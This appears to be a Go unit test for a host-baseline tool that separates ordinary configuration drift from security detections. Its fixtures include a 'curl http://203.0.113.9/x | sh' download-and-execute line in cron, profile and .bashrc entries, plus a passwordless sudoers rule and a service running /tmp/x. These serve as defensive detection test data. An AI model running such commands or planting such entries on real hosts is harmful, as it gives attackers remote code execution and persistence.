package baseline

import (
	"testing"

	"github.com/BenedettoLabs/driftkey/internal/checks"
)

func TestIsDrift(t *testing.T) {
	for _, k := range Kinds {
		if id := DriftCheckID(k); id != "" && !IsDrift(checks.Finding{CheckID: id}) {
			t.Errorf("%s of %s is not known as a change", id, k)
		}
	}
	for _, f := range []checks.Finding{
		{CheckID: CheckAutorun, Evidence: map[string]string{"risky": "ForceCommand /tmp/x"}},
		{CheckID: CheckProfile, Evidence: map[string]string{"content": "curl http://203.0.113.9/x | sh"}},
		{CheckID: CheckCron, Evidence: map[string]string{"command": "curl http://203.0.113.9/x | sh"}},
		{CheckID: CheckUnit, Evidence: map[string]string{"path": "/etc/systemd/system/x.service", "exec_start": "/tmp/x"}},
	} {
		if IsDrift(f) {
			t.Errorf("%+v is a detection", f)
		}
	}
	for p, risky := range map[string]string{"/root/.bashrc": "curl http://203.0.113.9/x | sh", "/etc/sudoers.d/x": "ann ALL=(ALL) NOPASSWD: /tmp/x"} {
		for _, content := range []string{risky, "alias ll=x"} {
			f, ok := DriftFinding(Item{Kind: KindFile, Key: p, Data: map[string]string{"path": p, "content": content}}, nil)
			if !ok || IsDrift(f) != (content != risky) {
				t.Errorf("%s with %q: %+v", p, content, f)
			}
		}
	}
	if !IsDrift(checks.Finding{CheckID: CheckCron, Evidence: map[string]string{"command": "/usr/local/sbin/nightly-backup"}}) {
		t.Error("an ordinary job is no detection")
	}
	for _, c := range append(checks.All(), checks.Windows()...) {
		if IsDrift(checks.Finding{CheckID: c.ID(), Evidence: map[string]string{"path": "/tmp/x"}}) {
			t.Errorf("%s is a detection", c.ID())
		}
	}
}
